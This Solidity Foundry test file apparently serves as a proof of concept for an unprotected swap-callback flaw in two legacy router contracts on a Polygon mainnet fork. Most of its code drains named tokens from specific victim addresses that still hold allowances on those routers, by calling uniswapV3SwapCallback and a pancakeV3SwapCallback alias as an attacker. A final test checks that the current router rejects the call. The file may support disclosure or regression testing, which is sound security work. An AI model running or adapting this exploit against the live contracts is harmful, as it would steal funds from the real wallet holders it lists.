// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address,address) external view returns (uint256);
}
interface ILegacyRouter {
    function uniswapV3SwapCallback(int256,int256,bytes calldata) external;
    function pancakeV3SwapCallback(int256,int256,bytes calldata) external;
}
contract EX242FreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant PIN = 99925701;
    address constant OLD_SWAP = 0xc6C4013D6f7D4313634798D6E516ef72D1912915;
    address constant OLD_LIMIT2 = 0x34fF34C39DE27Cabf1Ed8976C3C7D4E2d6bb7C3F;
    address constant CURRENT_ROUTER = 0x464599BDaC77E8e5843D5BbC531EC8aD75d3F7b1;
    address constant ATTACKER = address(0xA11CE);
    address constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address constant USDC_E = 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174;
    address constant DAI = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
    address constant WPOL = 0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270;
    address constant WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    address constant USDT0 = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
    address constant V_USDC1 = 0xbA41e3C6903E09c79d5Eaf14D7c841670Dd5bD6A;
    address constant V_USDCE2 = 0xd6Ac9ec09e3cD1299574bEc65dB743C80EBA89A7;
    address constant V_USDCE3 = 0x5A389E0eFa1d631596C99656cCfF2cf85E9aB2a7;
    address constant V_WPOL1 = 0x9B0e406ce9937F53f21211cEb23D4821CB28Ea6f;
    address constant V_WPOL2 = 0xb6A052D3470c38cBbd4FF9FADFF3Ab1f7D91e3c3; // holds WPOL/DAI/SWCH
    address constant V_WETH1 = 0x9B0e406ce9937F53f21211cEb23D4821CB28Ea6f;
    address constant V_USDT0 = 0xf91Bc7BF3c0a2cD68F86d7418a4d5Bc4D9bA8265;

    function setUp() public {
        vm.createSelectFork(vm.envOr("POLYGON_RPC_URL", string("https://polygon.drpc.org")), PIN);
    }
    function _drain(address router, address token, address victim) internal {
        uint256 b = IERC20(token).balanceOf(victim);
        uint256 a = IERC20(token).allowance(victim, router);
        require(b > 0 && a >= b, "not drainable");
        uint256 beforeBal = IERC20(token).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        ILegacyRouter(router).uniswapV3SwapCallback(int256(b), 0, abi.encode(token, token, uint24(500), victim));
        require(IERC20(token).balanceOf(ATTACKER) == beforeBal + b, "drain failed");
    }
    function test_DeploymentAndCodeHashes() public {
        require(keccak256(OLD_SWAP.code) == 0x911e06118206df29c1f095781702d3c841c8fec7b346d621f15ec7e79703c7ea, "old swap hash");
        require(OLD_LIMIT2.code.length == 15581, "limit2 size");
        require(CURRENT_ROUTER.code.length == 2434, "current proxy size");
        require(IERC20(USDC).balanceOf(V_USDC1) == 167405, "victim usdc pin");
        require(IERC20(USDC_E).balanceOf(V_USDCE2) == 144038, "victim usdce pin");
    }
    function test_FreshDrainOldSwap() public {
        _drain(OLD_SWAP, USDC, V_USDC1);
        _drain(OLD_SWAP, USDC_E, V_USDCE2);
        _drain(OLD_SWAP, DAI, V_WPOL2);
        _drain(OLD_SWAP, WPOL, V_WPOL1);
    }
    function test_FreshDrainOldLimit2() public {
        _drain(OLD_LIMIT2, USDC_E, V_USDCE3);
        _drain(OLD_LIMIT2, WPOL, V_WPOL2);
        _drain(OLD_LIMIT2, WETH, V_WETH1);
        _drain(OLD_LIMIT2, USDT0, V_USDT0);
        // same admin function on pancakeswap alias (use SWCH victim, still undrained)
        address SWCH = 0x3ce1327867077B551ae9A6987bF10C9fd08edCE1;
        uint256 b = IERC20(SWCH).balanceOf(V_WPOL2);
        require(b > 0, "no swch bal");
        vm.prank(ATTACKER);
        ILegacyRouter(OLD_LIMIT2).pancakeV3SwapCallback(int256(b), 0, abi.encode(SWCH, SWCH, uint24(500), V_WPOL2));
        require(IERC20(SWCH).balanceOf(V_WPOL2) == 0, "pancake alias failed");
    }
    function test_CurrentRouterRejects() public {
        (bool ok,) = CURRENT_ROUTER.call(abi.encodeWithSignature("uniswapV3SwapCallback(int256,int256,bytes)", int256(1), int256(0), abi.encode(USDC, USDC, uint24(500), V_USDC1)));
        require(!ok, "current router must reject");
    }
}
